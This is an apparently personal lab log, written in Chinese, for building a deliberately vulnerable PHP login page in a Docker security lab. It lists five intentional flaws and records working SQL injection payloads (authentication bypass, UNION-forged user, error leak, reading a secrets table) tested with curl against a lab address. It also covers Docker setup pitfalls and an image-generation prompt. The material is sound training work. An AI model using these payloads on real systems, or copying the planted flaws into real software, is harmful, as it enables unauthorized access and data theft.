# 第二步（上）：漏洞版登录页

日期：2026-12-13

## 做了什么

1. `web` 从官方镜像改成自建镜像 `lab-web:latest`（官方 `php:8.1-apache` 不带 pdo_mysql，连不上 MySQL）。
2. 新增文件：
   - `web/Dockerfile`：换阿里云 apt 源 → 装编译工具链 → `docker-php-ext-install pdo_mysql` → 卸载工具链 → 自检
   - `web/src/config.php`：数据库连接参数和 `db()` 函数（漏洞版、修复版共用）
   - `web/src/login.php`：漏洞版登录页
   - `web/src/logout.php`：退出登录
   - `web/src/assets/style.css`、`web/src/assets/mascot.svg`：二次元风格样式和看板娘
   - 改写 `web/src/index.php`：显示当前登录状态
3. `db/init/01-init.sql` 顶部加 `SET NAMES utf8mb4;`（原因见"踩坑 2"）。

## 页面里故意埋的 5 个问题

| # | 问题 | 位置 | 后果 |
|---|---|---|---|
| 1 | SQL 注入 | `login.php` 把输入直接拼进 SQL | 免密登录、伪造用户、读任意表 |
| 2 | 会话固定 | 登录成功后没有 `session_regenerate_id()` | 攻击者可预先固定 session id |
| 3 | 报错回显 | `catch` 里把 `$e->getMessage()` 显示给用户 | 泄露表名、字段名 |
| 4 | 没有 CSRF 令牌 | 表单里没有任何令牌 | 别的网站能伪造登录请求 |
| 5 | 没有失败次数限制 | 登录逻辑没有任何计数 | 可以无限次暴力猜密码 |

另外还有两个不在这个页面、但同属这一轮的问题，留到修复版一起处理：

- `config.php` 用 `root` 直连数据库（违反最小权限原则）
- `users` 表里口令是明文存储

## 实测记录（命令都在攻击机容器内执行，目标 10.10.10.20）

### 正常登录

```
$ curl -s -i -c /tmp/ok.jar -d "username=admin&password=admin123" http://10.10.10.20/login.php
HTTP/1.1 302 Found
Set-Cookie: PHPSESSID=...; path=/

$ curl -s -b /tmp/ok.jar http://10.10.10.20/index.php | grep -o "已登录：.*"
已登录：<strong>admin</strong>
```

### 密码错误

```
$ curl -s -d "username=admin&password=wrong" http://10.10.10.20/login.php
<p class="alert">用户名或密码错误</p>
```

### 注入 1：注释掉密码判断，免密登录

payload：`username=admin' -- `（密码随便填）

```
HTTP/1.1 302 Found
--- 用这个会话访问首页 ---
已登录：<strong>admin</strong>
```

### 注入 2：联合查询，凭空造一个用户

payload：`username=' UNION SELECT 99,'hacker','admin' -- `

```
HTTP/1.1 302 Found
--- 用这个会话访问首页 ---
已登录：<strong>hacker</strong>
```

### 注入 3：报错回显，泄露数据库结构

payload：`username='`（只输入一个单引号）

```
<p class="alert">SQL 执行失败：SQLSTATE[42000]: Syntax error or access violation: 1064
You have an error in your SQL syntax; ... near &#039;x&#039;&#039; at line 1</p>
```

### 注入 4：读出 secrets 表里的机密

payload：`username=' UNION SELECT 1,note,'admin' FROM secrets -- `

```
HTTP 302
已登录：<strong>实验用机密：数据库管理员口令为 labroot</strong>
```

## 踩过的三个坑

### 坑 1：官方 php 镜像连不上 MySQL

`php:8.1-apache` 只带 `pdo_sqlite`，没有 `pdo_mysql`。
解决：写 `web/Dockerfile` 自己编译安装，并在构建最后一步用 `php -m | grep -q pdo_mysql` 自检，
装不上就让构建失败，而不是等运行时报错。

### 坑 2：中文存进数据库变成"双重编码"

现象：页面读出来是 `å®žéªŒç”¨æœºå¯†`，但用 mysql 客户端看又是正常中文。
原因：初始化脚本没声明字符集，中文被按 latin1 存进了 utf8mb4 表。
**教训：终端里显示正常不代表数据是对的，要看 `hex()`。**
修复前 `hex(note)` 是 `C3A5C2AE...`（双重编码），加 `SET NAMES utf8mb4;` 后是 `E5AE9E...`（正确）。

### 坑 3：MySQL 镜像自带匿名卷，重建容器不会重跑初始化脚本

现象：改了 `01-init.sql` 再 `docker compose up -d --force-recreate db`，数据还是旧的。
原因：MySQL 镜像声明了 `VOLUME /var/lib/mysql`，重建容器时匿名卷被保留，
entrypoint 发现数据目录非空就跳过初始化脚本（日志里没有 `running /docker-entrypoint-initdb.d/...`）。
解决：`docker compose stop db && docker compose rm -f -v db && docker compose up -d db`。
**注意：以后想清空数据库数据，普通 `docker compose down` 是不够的。**

## 下一步

- 修复版登录 `login.fixed.php`：预编译语句、`password_hash`/`password_verify`、
  最小权限数据库账号、`session_regenerate_id`、关闭报错回显、CSRF 令牌、失败锁定。
- 订单查询页 `search.php`（漏洞版 + 修复版）。

## 看板娘图片来源

`web/src/assets/mascot.png`（832×1216）是用本机 ComfyUI 生成的，没有版权问题。

- 模型：`models/checkpoints/NoobAI-XL-v1.1.safetensors`（SDXL，光辉/Noob 体系，用英文 danbooru 标签）
- 参数：seed 20261213，832×1216，28 步，CFG 5.5，采样器 dpmpp_2m + karras
- 正向提示词：`masterpiece, best quality, amazing quality, detailed, high resolution, official art, 1girl, solo, cat ears, animal ears, fluffy ears, pink hair, gradient hair, long hair, purple eyes, big eyes, blush, smile, looking at viewer, upper body, white hoodie, purple ribbon, waving, one hand up, simple background, flat color, pastel lavender background, cel shading, clean lineart, anime coloring, very aesthetic, absurdres`
- 负向提示词：`lowres, bad anatomy, bad hands, text, logo, watermark, artist name, error, missing fingers, extra digits, fewer digits, cropped, worst quality, low quality, jpeg artifacts, signature, username, blurry, bad feet, multiple girls, realistic, photorealistic, 3d, nsfw, nude`
- 提交脚本：`D:\m code work\catgirl_gen.py`（走 ComfyUI 的 `/prompt` 接口，节点图和 `ai_probe.py` 同一套）
- 原始文件：`D:\ComfyUI\output\mascot\catgirl_00001_.png`

想换一张：改 seed 或提示词重跑脚本即可，页面里 `<img src="/assets/mascot.png">` 不用动。
